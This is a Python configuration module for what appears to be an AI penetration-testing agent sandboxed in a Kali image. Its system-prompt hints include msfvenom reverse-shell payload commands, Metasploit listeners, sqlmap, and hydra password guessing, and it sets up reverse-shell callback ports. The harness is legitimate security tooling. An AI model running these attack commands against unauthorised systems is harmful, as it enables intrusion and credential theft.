"""Pi session configuration and the hardened command line.

Commands are explicit argv (no shell), JSON-encoded one per line; secret values
never reach the logs. Files written into the agent workspace use ``O_NOFOLLOW``
after an ``lstat`` directory check, because the agent can plant a symlink in its
own workspace."""

from __future__ import annotations

import ipaddress
import os
import socket
from dataclasses import dataclass, field
from typing import Any, Optional, Protocol, runtime_checkable

from ...core import AgentDescriptor
from ...core.agent import Process, ProcessSpec
from .errors import RPCProtocolError

__all__ = [
    "Config",
    "DEFAULT_IMAGE",
    "DEFAULT_REVERSE_PORT",
    "MAX_RPC_FRAME_BYTES",
    "ReverseShell",
    "Starter",
    "build_command",
    "compose_system_prompt",
    "derived_host_port",
    "discover_skills",
    "merge_config",
    "reverse_shell_env",
]

#: Pinned image the SDK ships for Pi in Kali.
DEFAULT_IMAGE = "ghcr.io/red-copilot/harness-pi-kali:0.1.0"

#: Maximum bytes in one RPC frame (Go ``maxRPCFrameBytes``).
MAX_RPC_FRAME_BYTES = 4 << 20

DEFAULT_REVERSE_PORT = 4444


@dataclass
class ReverseShell:
    """Controlled callback channel (Go ``ReverseShell``)."""

    host: str = ""
    ports: list[int] = field(default_factory=list)
    host_ports: list[int] = field(default_factory=list)

    @classmethod
    def from_dict(cls, data: Any) -> "ReverseShell":
        if not isinstance(data, dict):
            return cls()
        return cls(
            host=str(data.get("host") or ""),
            ports=[int(port) for port in (data.get("ports") or [])],
            host_ports=[int(port) for port in (data.get("host_ports") or [])],
        )


@dataclass
class Config:
    """Immutable Pi adapter configuration (Go ``Config``).

    A request's ``AgentDescriptor.runtime`` dict may override these fields with
    the same shape.
    """

    provider: str = ""
    model: str = ""
    thinking: str = ""
    system_prompt: str = ""
    models_json: str = ""
    tools: list[str] = field(default_factory=list)
    extra_args: list[str] = field(default_factory=list)
    skills: list[str] = field(default_factory=list)
    image: str = ""
    # CLIs the image actually ships; rendered into the system prompt.
    toolchain: list[str] = field(default_factory=list)
    # One inbound path into the sandbox for reverse-shell handlers.
    reverse_shell: Optional[ReverseShell] = None

    @classmethod
    def from_dict(cls, data: Any) -> "Config":
        """Decode a runtime-config mapping, ignoring unknown fields (Go JSON)."""
        if not isinstance(data, dict):
            return cls()
        shell = data.get("reverse_shell")
        return cls(
            provider=str(data.get("provider") or ""),
            model=str(data.get("model") or ""),
            thinking=str(data.get("thinking") or ""),
            system_prompt=str(data.get("system_prompt") or ""),
            models_json=str(data.get("models_json") or ""),
            tools=[str(item) for item in (data.get("tools") or [])],
            extra_args=[str(item) for item in (data.get("extra_args") or [])],
            skills=[str(item) for item in (data.get("skills") or [])],
            image=str(data.get("image") or ""),
            toolchain=[str(item) for item in (data.get("toolchain") or [])],
            reverse_shell=ReverseShell.from_dict(shell) if shell is not None else None,
        )


def merge_config(base: Config, override: Config) -> Config:
    """Overlay non-empty override fields onto ``base`` (Go ``mergeConfig``)."""
    merged = Config(
        provider=base.provider,
        model=base.model,
        thinking=base.thinking,
        system_prompt=base.system_prompt,
        models_json=base.models_json,
        tools=list(base.tools),
        extra_args=list(base.extra_args),
        skills=list(base.skills),
        image=base.image,
        toolchain=list(base.toolchain),
        reverse_shell=base.reverse_shell,
    )
    if override.provider:
        merged.provider = override.provider
    if override.model:
        merged.model = override.model
    if override.thinking:
        merged.thinking = override.thinking
    if override.system_prompt:
        merged.system_prompt = override.system_prompt
    if override.models_json:
        merged.models_json = override.models_json
    if override.tools:
        merged.tools = list(override.tools)
    if override.extra_args:
        merged.extra_args = list(override.extra_args)
    if override.skills:
        merged.skills = list(override.skills)
    if override.image:
        merged.image = override.image
    if override.toolchain:
        merged.toolchain = list(override.toolchain)
    if override.reverse_shell is not None:
        merged.reverse_shell = override.reverse_shell
    return merged


# --- hardened command construction -------------------------------------------


@runtime_checkable
class Starter(Protocol):
    """Starts one agent process (Go ``Starter``)."""

    def start(self, spec: ProcessSpec) -> Process:
        ...


def _identifier(value: str, fallback: str) -> str:
    """Mirror ``internal/naming.Identifier`` without importing another adapter."""
    out: list[str] = []
    for char in value:
        if (
            ("a" <= char <= "z")
            or ("A" <= char <= "Z")
            or ("0" <= char <= "9")
            or char in "-_"
        ):
            out.append(char)
        else:
            out.append("_")
    return "".join(out) if out else fallback


def _tools_for_role(role: str) -> list[str]:
    if role == "reasoner":
        # The Reasoner cannot explore or run shell commands, but it must write
        # the protocol report consumed by the engine.
        return ["read", "write"]
    return ["read", "bash", "edit", "write"]


def build_command(
    agent: AgentDescriptor,
    role: str,
    config: Config,
    *skills: str,
) -> list[str]:
    """Return the fixed, hardened Pi RPC command line (Go ``BuildCommand``)."""
    del agent  # retained for parity with the Go signature
    args = [
        "pi",
        "--mode",
        "rpc",
        "--no-session",
        "--no-approve",
        "--no-context-files",
        "--no-extensions",
        "--no-mcp",
        "--no-prompt-templates",
        "--no-themes",
        "--no-skills",
    ]
    for skill in skills:
        args.extend(["--skill", skill])
    for skill in config.skills:
        args.extend(["--skill", skill])
    tools = list(config.tools) if config.tools else _tools_for_role(role)
    args.extend(["--tools", ",".join(tools), "--offline"])
    if config.provider:
        args.extend(["--provider", config.provider])
    if config.model:
        args.extend(["--model", config.model])
    if config.thinking:
        args.extend(["--thinking", config.thinking])
    prompt = compose_system_prompt(config)
    if prompt:
        args.extend(["--append-system-prompt", prompt])
    args.extend(config.extra_args)
    return args


# --- system prompt / toolchain ------------------------------------------------

_TOOL_HINTS: dict[str, str] = {
    "nuclei": "template-driven vulnerability scan; the set lives in "
    "$NUCLEI_TEMPLATES (/opt/nuclei-templates). `nuclei -u URL -t "
    "/opt/nuclei-templates/http -severity medium,high,critical -silent`. A "
    "template id is also the citation for the finding.",
    "searchsploit": "offline ExploitDB. `searchsploit <product> <version>`; "
    "`searchsploit -m <EDB-ID>` copies the exploit into the workspace; "
    "`searchsploit --cve CVE-2021-41773` maps a CVE to exploits.",
    "msfconsole": "`msfconsole -q -x 'use multi/handler; set PAYLOAD ...; set "
    "LHOST $REVERSE_HOST; set LPORT $REVERSE_PORT; run'` for a listener, or a "
    "module plus `set RHOSTS` for exploitation.",
    "msfvenom": "`msfvenom -p linux/x64/shell_reverse_tcp LHOST=$REVERSE_HOST "
    "LPORT=$REVERSE_PORT -f elf -o /workspace/payload` builds the payload for "
    "the published channel.",
    "nmap": "`nmap -sV -Pn -p- --min-rate 2000 HOST` for service and version "
    "discovery.",
    "sqlmap": "`sqlmap -u URL --batch --level 3 --risk 2 --dbs`; start with the "
    "injection point you already proved.",
    "ffuf": "`ffuf -u URL/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc all "
    "-fs 0`.",
    "gobuster": "`gobuster dir -u URL -w /usr/share/wordlists/dirb/common.txt "
    "-q`.",
    "hydra": "`hydra -l user -P /usr/share/wordlists/rockyou.txt HOST "
    "http-post-form ...` for credential guessing.",
    "playwright": "headless browser for pages that need JavaScript: `playwright "
    "screenshot --browser chromium URL out.png`.",
    "curl": "the default for HTTP probing; prefer it over writing a client.",
}

_KNOWLEDGE_TOOLS = ("nuclei", "searchsploit", "msfconsole", "msfvenom")


def _has_knowledge_tool(toolchain: list[str]) -> bool:
    return any(tool.strip() in _KNOWLEDGE_TOOLS for tool in toolchain)


def _join_ints(values: list[int]) -> str:
    return ",".join(str(value) for value in values)


def compose_system_prompt(config: Config) -> str:
    """Append the facts an agent cannot discover cheaply (Go ``composeSystemPrompt``)."""
    out: list[str] = []
    prompt = config.system_prompt.strip()
    if prompt:
        out.append(prompt)
    if config.toolchain:
        if out:
            out.append("")
        if _has_knowledge_tool(config.toolchain):
            out.append(
                "Knowledge rule: once you have a product name and a version, look it up "
                "before writing an exploit yourself. A hit gives you a reusable module and a "
                "citable id (EDB, CVE or template); a hand-rolled payload gives you neither."
            )
        out.append("Tooling installed in this image (verified, not optional):")
        for tool in config.toolchain:
            name = tool.strip()
            if not name:
                continue
            hint = _TOOL_HINTS.get(name)
            out.append(f"- {name}: {hint}" if hint else f"- {name}")
        out.append(
            "Reach for these before writing your own scanner: a tool result is evidence, "
            "a hand-rolled probe usually is not. Quote the exact command and its output when you "
            "report a finding."
        )
    if config.reverse_shell is not None:
        if out:
            out.append("")
        ports = _join_ints(config.reverse_shell.ports) or str(DEFAULT_REVERSE_PORT)
        out.append(
            "Controlled channel: the sandbox publishes a port the target can reach. "
            "The payload must dial $REVERSE_HOST:$REVERSE_PORT (published host port: "
            f"{ports}"
            "); the listener inside the sandbox binds $REVERSE_LISTEN_PORT. "
            "Read them from the environment, never guess, never use localhost. "
            "If a reverse connection does not arrive, test reachability first "
            "(curl/nc from the target side is not available, so check the listener with "
            "`ss -ltnp`) and fall back to a bind shell or a file-based channel rather than "
            "retrying the same payload."
        )
    return "\n".join(out)


def _split_host_port(address: str) -> tuple[str, int]:
    text = address.strip()
    if not text:
        return "", 9
    if text.startswith("["):
        end = text.find("]")
        if end != -1:
            host = text[1:end]
            rest = text[end + 1 :]
            port = rest[1:] if rest.startswith(":") else ""
            return host, int(port) if port.isdigit() else 9
    if text.count(":") == 1:
        host, port = text.rsplit(":", 1)
        return host, int(port) if port.isdigit() else 9
    return text, 9


def _local_address_for(addresses: list[str]) -> str:
    """Routing lookup, never loopback (Go ``localAddressFor``)."""
    for address in addresses:
        host, port = _split_host_port(address)
        if not host:
            continue
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
                sock.settimeout(0.3)
                sock.connect((host, port))
                local = sock.getsockname()[0]
        except (OSError, ValueError, OverflowError):
            continue
        try:
            parsed = ipaddress.ip_address(local)
        except ValueError:
            continue
        if not parsed.is_loopback and not parsed.is_unspecified:
            return local
    return ""


def derived_host_port(session_id: str, index: int) -> int:
    """Stable 41000-48999(x) host port derived from the session id (FNV-1a)."""
    value = 2166136261
    for byte in session_id.encode("utf-8"):
        value ^= byte
        value = (value * 16777619) & 0xFFFFFFFF
    return 41000 + (value % 8000) + index


def reverse_shell_env(
    shell: Optional[ReverseShell],
    addresses: list[str],
    session_id: str,
) -> tuple[dict[str, str], list[str]]:
    """Return (env, publish) for the controlled channel (Go ``ReverseShellEnv``)."""
    if shell is None:
        return {}, []
    container_ports = list(shell.ports) or [DEFAULT_REVERSE_PORT]
    host_ports = list(shell.host_ports) or [
        derived_host_port(session_id, index) for index in range(len(container_ports))
    ]
    if len(host_ports) != len(container_ports):
        raise RPCProtocolError(
            f"reverse_shell: {len(host_ports)} host ports for "
            f"{len(container_ports)} container ports"
        )
    host = shell.host or _local_address_for(addresses)
    if not host:
        raise RPCProtocolError(
            "reverse_shell: cannot derive an address the target can reach"
        )
    publish: list[str] = []
    for index, container_port in enumerate(container_ports):
        if not 1 <= container_port <= 65535:
            raise RPCProtocolError(
                f"reverse_shell: port {container_port} is out of range"
            )
        host_port = host_ports[index]
        if not 1 <= host_port <= 65535:
            raise RPCProtocolError(
                f"reverse_shell: host port {host_port} is out of range"
            )
        publish.append(f"{host_port}:{container_port}")
    env = {
        "REVERSE_HOST": host,
        # The payload dials these; the listener binds REVERSE_LISTEN_PORT.
        "REVERSE_PORT": str(host_ports[0]),
        "REVERSE_PORTS": _join_ints(host_ports),
        "REVERSE_LISTEN_PORT": str(container_ports[0]),
    }
    return env, publish


# --- skills -------------------------------------------------------------------


def discover_skills(root: str) -> list[str]:
    """Return ``/skills/<name>`` for each child directory holding ``SKILL.md``."""
    if not root:
        return []
    try:
        entries = sorted(os.scandir(root), key=lambda entry: entry.name)
    except FileNotFoundError:
        return []
    except OSError as err:
        raise RPCProtocolError(f"discover skills: {err}") from err
    skills: list[str] = []
    for entry in entries:
        if not entry.is_dir():
            continue
        skill_path = os.path.join(root, entry.name, "SKILL.md")
        try:
            os.stat(skill_path)
        except FileNotFoundError:
            continue
        except OSError as err:
            raise RPCProtocolError(f"discover skills: {err}") from err
        if not os.path.isdir(skill_path):
            skills.append("/skills/" + entry.name)
    return skills
